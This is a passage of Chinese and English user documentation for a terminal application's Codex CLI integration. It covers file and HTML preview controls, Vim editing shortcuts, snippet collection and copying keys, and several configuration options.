| **Bookmarks** 或 `Alt+Shift+PageUp` / `Alt+Shift+PageDown` | 从列表选择书签，或按页码顺序循环跳转。按 `Ctrl+J` 输入 `#2` 后回车可跳到第 2 个书签 |
| `Ctrl+J` 或点击页码框 | 输入页码后按 `Enter` 跳转。`.+2` 向后翻两页，`.-2` 向前翻两页，`50%` 到中间页，`$` 到末页。支持全角输入 |
| `Ctrl+J` 后输入 `3:12`、`3:12:5` 或 `3:12-16` | 跳到第 3 页的第 12 行、该行第 5 列，或选中第 12 至 16 行。行号从各页开头算起 |
| **Copy position** 或 `Ctrl+Alt+Y` | 复制多页文档的页码或选中位置，如 `3:5`、`3:5:2`、`3:5-8`。在同一文档按 `Ctrl+J`，粘贴后按回车跳回 |
| **Reload** 或 `Ctrl+R` | 重新读取当前页。文件缩短、原页码不存在时回到第一页。解码失败时保留上次成功的预览 |
| **Open in default app** 或 `Ctrl+O` | 用系统默认应用打开原文件，即使预览解码失败也可使用。若系统报告打开失败，提示会显示在当前预览内 |
| `Esc` 或 **Close** | 关闭预览，返回原会话。查找栏打开时，`Esc` 先关闭查找栏 |

每份预览最多保存 64 个书签，按页码排序。关闭预览、换文件或总页数变化会清空书签，原文件不受影响。

在 Codex 文件栏按 `o` 打开的源码和纯文本不超过 4 MiB 时，可以翻页读到末尾。格式化的 JSON、TopoJSON、PLIST，以及从 DOCX 系列、ODT 和 EML 中提取的长文本也支持翻页。

详见[支持的格式、依赖和预览限制](docs/codex-native-preview.md)。

KRA、KRZ 和 ORA 优先显示合并图。Sketch、ODG、OTG、FCStd 和 3MF 可查看内嵌缩略图。CBZ 按文件名中的数字顺序翻图，末尾保留文件清单。

CSV、TSV、TAB、PSV、XLSX、ODS 和 SQLite 每页最多显示 200 条记录并重复表头。宽表每 16 列一页，后续列组重复首列方便对照，翻完所有列再看下一批记录。工作簿和数据库按连续页码切换到下一张表。按 `Ctrl+J` 可直接跳到指定页。

侧栏还可以用翻页键切换 OBJ、STL 和 ASCII PLY 的四个视角，或在 GPX、KML 和 GeoJSON 的离线图形与原文之间切换。ICS、IFB 与 vCard 文件按日程或联系人翻页。较长的日程说明、联系人备注、EPUB 章节以及 PowerPoint 和 ODP 幻灯片文字可分段继续阅读。

IPYNB 每 20 个单元一组，仅显示源码。归档清单每 200 项一组，最多列出前 10,000 项，每个名称最多显示 512 个字符。长单元、地图原文和归档清单超过单页容量时可以继续翻页。

NPY、NPZ 的数值向量和矩阵支持分区翻页。长日志、字幕、JSONL 和 NDJSON 超出单页容量时会标出分段序号。独立的 gzip、bzip2 和 xz 压缩文本解压后不超过 4 MiB 时也可分页阅读。

**HTML 网页预览**　在源码侧栏按 `o` 或双击标签上的文件名，在独立的 WebKitGTK 窗口中渲染本地 `.html`、`.htm` 或 `.xhtml`。单击文件链接只看源码，不运行脚本。按 `Ctrl+R` 或 `F5` 刷新。按 `Esc` 依次收起缩放菜单、查找栏和预览窗口，`Ctrl+W` 可直接关闭窗口。原会话和源码仍保留。

**页内查找**　按 `Ctrl+F` 或点击放大镜查找渲染后的文字，默认忽略大小写。按 `F3` 或在查找框中按 `Enter` 跳到下一处，加按 `Shift` 返回上一处，首尾循环。查找栏打开时，按 `Ctrl+I`（**Aa**）区分大小写，按 `Ctrl+B`（**Ab…**）限定词首。两项可组合。查找 `alpha` 时，词首模式会命中 `alphabet`，跳过 `xalpha`。

搜索词最长 1,024 个字符。若粘贴后显示 `Max 1024 chars`，请缩短并核对搜索词。每次跳转或刷新都会重新计数，页面脚本增删文字后也能查看最新结果。刷新时会保留查找词和选项，避免跳回第一处。收起查找栏后，按 `F3` 继续查找。切换文档会清除查找词和选项。

**缩放**　`Ctrl++` 或 `Ctrl+=` 放大，`Ctrl+-` 缩小，`Ctrl+0` 恢复 100%。数字小键盘上的加、减和零也可配合 `Ctrl` 使用。点击标题栏的百分比，可在 30% 到 300% 之间逐档调整。刷新会保留缩放比例。

**Live**　网页预览默认自动更新。保存页面或已加载的本地资源后，连续保存会合并为一次刷新。加载期间的更改会等本次加载结束后再刷新。若当前段落有稳定的 HTML `id`，即使上方增删了内容，预览也会尽量把它留在屏幕原处。找不到该段落时恢复滚动偏移，旧版 WebKit 使用内置的位置恢复功能。

编辑器暂时移走页面时，Live 会保留已显示的内容并提示 **Waiting for page to be saved…**。即使在文件缺失时手动刷新，仍可修改查找词和选项。页面恢复后会按最新设置查找。只要同一页面仍请求此前加载过的样式表或脚本，它们稍后恢复时也会自动更新。每页最多监听 128 个文件，包括等待恢复的文件。

刷新会重新运行脚本，可能重置表单。点击 **Live** 或按 `Ctrl+Shift+R` 可暂停或恢复自动更新。用 `Alt+←` 和 `Alt+→` 在本地页面间后退和前进。标题栏显示当前文件，**Open in browser** 始终打开最初的文件。

预览支持 JavaScript，可加载页面同目录及子目录中的常用资源（不跟随符号链接，单个文件上限 64 MiB）。页面依赖 CDN 或上级目录资源时，点 **Open in browser** 或按 `Ctrl+O` 用系统浏览器打开原文件。Linux 原生预览使用 `/usr/bin/python3`，Debian/Ubuntu 上的可选依赖为 `python3-gi`、`gir1.2-gtk-3.0` 和 `gir1.2-webkit2-4.1`。预览组件不可用时，优先使用系统浏览器，最后交给 `xdg-open`。

| 操作 | 效果 |
| --- | --- |
| `h` | 按页查看文件、摘录、工具和导航快捷键。8 秒内再按一次翻页，停顿 8 秒后从第一页开始。 |
| `o` 或双击标签上的文件名 | HTML 打开网页预览。其他文件在右侧 **Files** 中预览，可选 **Open in default app**。 |
| `e` | 用 Vim9 编辑源码，包括 HTML、TSX 和 SVG。其他媒体仍用系统应用打开。 |
| 双击可见行号 | 用 Vim9 直接编辑该行。单击保留原本的预览操作。 |
| `f` | 打开文件所在目录。 |
| `y` | 复制 Markdown 引用，带绝对路径和识别到的行号，例如 `[app.rs:42-45](/work/app.rs#L42-L45)`。 |
| `x` | 复制带文件链接、行号和语言标记的 Markdown 代码块。 |
| `r` | 只复制源码，保留缩进并合并屏幕折行。 |
| `a` | 收集当前代码段，显示已收集数量，保持剪贴板不变。 |
| `i` | 核对合集，显示已收集数量或首个失效项的序号。 |
| `l`（小写 L） | 只复制合集中的 Markdown 链接，每行一个，带路径和行号。 |
| `w` | 按收集顺序复制所有链接和代码块。 |
| `0` | 复制合并后的 Markdown，标题仅含文件编号、文件名和行号，省去本机目录。 |
| `1`–`8` | 按收集顺序只复制指定的一段，标题省去本机目录。其他段落失效不影响复制。 |
| `9` | 原地合并同一文件内相邻或重叠的摘录，腾出空位。剪贴板保持不变。 |
| `n` | 在原文件中重新定位行号偏移的摘录，不写入剪贴板。 |
| `g` | 重新核对合集，移除所有内容已变或无法读取的摘录，保留其余摘录的顺序。 |
| `u` / `z` | 移除当前最后一段（不会撤销合并）/ 清空合集。 |
| `v` | 在当前文件打开 `:VimrcActions`，可搜索插件操作。 |
| `t` / `s` | 用 SimpleTree 定位当前文件，或用 SimpleFinderFiles 搜索项目文件。 |
| `b` / `d` | 用 SimpleGit 查看逐行提交记录，或对比当前文件与 HEAD。 |

五个插件快捷键和 `e` 采用相同的文件规则，沿用 `~/.vimrc`。缺少对应命令时仍可直接编辑。Git 视图需要已跟踪的文件。
Vim9 优先定位到高亮首行，临时标出可见的高亮范围。开始插入或切换文件时，标记自动消失。没有高亮时，滚动后定位到首个可见行号。
如果 Codex 标出了具体字符，Vim9 会在核对原文后跳到该列。窄栏隐藏行号时，滚动到首行右侧出现 `↑`。即使首行在文件中重复，`e` 和 `y` 也会用后续可见行核对位置。唯一匹配时直接定位到首行，底部带 `↓` 的未完折行也可用于定位。无法确认时由 Vim 自行恢复，`y` 只复制文件链接。

`x` 和 `r` 优先复制当前可见的高亮代码。没有高亮时，复制从首个可见行号开始的代码。窄栏隐藏行号时，如果高亮内容在文件里重复，会用可见的相邻行核对位置，只复制高亮部分。
既没有行号也没有高亮时，至少显示两个非空屏幕行，且可见内容须在原文中唯一匹配。在文件顶端，匹配须从第一行开始。
滚动后，确认首行右侧有 `↑`，并让首行从一条完整的非空代码行开始，即可用 `x`、`r` 复制或按 `a` 收集。若首行可能是折行的后半段，请加宽预览以显示行号。
复制前会核对本地 UTF-8 原文，文件上限为 1 MiB，选区上限为 256 个屏幕行和 64 KiB 源码。如果最后一行没显示完整、内容已变或路径指向符号链接，剪贴板保持不变。

**跨文件收集**　在实现文件和测试文件的预览中各按一次 `a`。想让 Codex 定位这两处代码时按 `l`，需要附上代码时按 `w`。两种格式都包含本地绝对路径，对外分享前请检查。
`a` 和 `x` 选取同一段代码。同一文件的不同范围可以分别加入，重复加入同一范围只会原位更新。合集最多 8 段，含链接、围栏和分隔符共 64 KiB。

**连续操作**　聚焦文件预览后，可以连按 `a`、`0` 收集并复制。连按 `a`、`z`、`l` 会先收集、再清空，最后因合集为空而保留剪贴板。
读取路径期间，后续的摘录快捷键按输入顺序等待。原预览恢复后才会继续处理。切换终端或前台进程会取消等待中的操作。通过路径视图打开编辑器或系统应用时，也会等原预览重新获得焦点。
同一选区连续按多次 `a` 时，首次成功摘录后会合并队列中紧接着的 `a`。如果中间按了 `z` 或 `u`，后面的 `a` 会重新读取。
搜索框和聊天输入框仍可正常输入这些字符。粘贴整串文字不会触发连按操作。

**快速输入后回车**　Codex CLI 0.179.0 可能把密集键入识别为粘贴，紧接着的回车会留在草稿里。先确认输入已显示、内容完整且尚未提交，再决定是否发送。
使用高速键盘或自动化输入时，可用 `codex -c disable_paste_burst=true` 启动单次会话。此选项会关闭 CLI 对连续字符的粘贴推断，未经括号粘贴协议标记的多行文本可能直接提交。粘贴多行内容时建议保留默认设置。

**减少重复上下文**　在同一文件里先收集第 8–10 行，再收集第 10–12 行。按 `0` 得到第 8–12 行，重叠的第 10 行只出现一次。按 `2` 仍能单独复制第 10–12 行。
`0` 按文件首次出现的顺序分组，组内按行号排列，只合并相邻或重叠的范围。分离的范围保持为独立代码块。不同目录中的同名文件用编号区分。执行 `g` 后保留的摘录按顺序重新编号。
数字键只省去标题中的目录。文件名和代码正文仍可能包含敏感信息，分享前请检查。

**腾出空位**　按 `9` 可将上例中的两段合成一个第 8–12 行的摘录。每组占用最早加入的位置，随后依次重新编号。中间有空档的范围仍分开保留。
任一段失效、合并后单段超过 256 行或合集超过 64 KiB 时，所有摘录保持原样。合并后按 `u` 会移除当前最后一段。想保留原编号时用 `0` 导出即可。

`0`、`l` 和 `w` 每次都会核对全部原文。任一段失效时，剪贴板保持不变。可等待文件恢复后按 `i` 复查，或在预览刷新后按 `a` 更新原范围。
例如在文件开头插入一行后，原来的第 42–45 行移到了第 43–46 行。先按 `n`，再按 `l` 或 `w` 复制。每段失效摘录都必须在原文件中按整行唯一匹配，纯空白段不参与迁移。任一段无法定位或两段指向同一范围时，整组合集保持原样。
只想保留仍有效的摘录时，按 `g` 再复制。`g` 也会移除暂时无法读取的摘录，只影响本终端内存里的合集，不修改文件。
合集按终端和前台 Codex 进程隔离。检查、清理和复制合集都不会切换当前预览。

用 `:q` 退出或 `:wq` 保存退出，回到原来的 Codex 会话。插件打开多个分窗时，保存后可用 `:qa` 一起退出。
Codex CLI 0.179.0 会在保存后自动刷新预览。读取路径会短暂切换到路径视图，只有 `y`、`x`、`r`、`l`、`w` 和 `0`–`8` 会写入剪贴板，不会自动粘贴或发送。

用 `JTERM_AGENT_SCROLLBACK=1` 启动终端可为 Codex 添加 `--no-alt-screen`，
将输出保留在主屏历史中。用户也可以直接传入此参数。
`CLAUDE_CODE_DISABLE_ALTERNATE_SCREEN=0 claude` 可显式使用 Claude 全屏模式。
用 `JTERM_AGENT_SCROLLBACK=0` 启动终端可关闭主屏 CLI 阅读适配及 Claude 的兼容默认值。

Click the **Agent Workspace** heading to show or hide the conversation group. This preserves terminal navigation and the active conversation; `agent_workspace_enabled` is saved in config and defaults to `true`. Background sessions keep running.

Fullscreen local Codex CLI wheel replies animate their verified moving text
rows while the prompt and input area stay fixed. Set
`codex_smooth_scroll = false` in Frost's configuration to disable this display
animation. Desktop reduced-motion preferences also disable it. Keyboard input,
pasting, selection and pointer presses stop the current animation. PTY wheel
reports and Codex's own scroll distance remain unchanged.
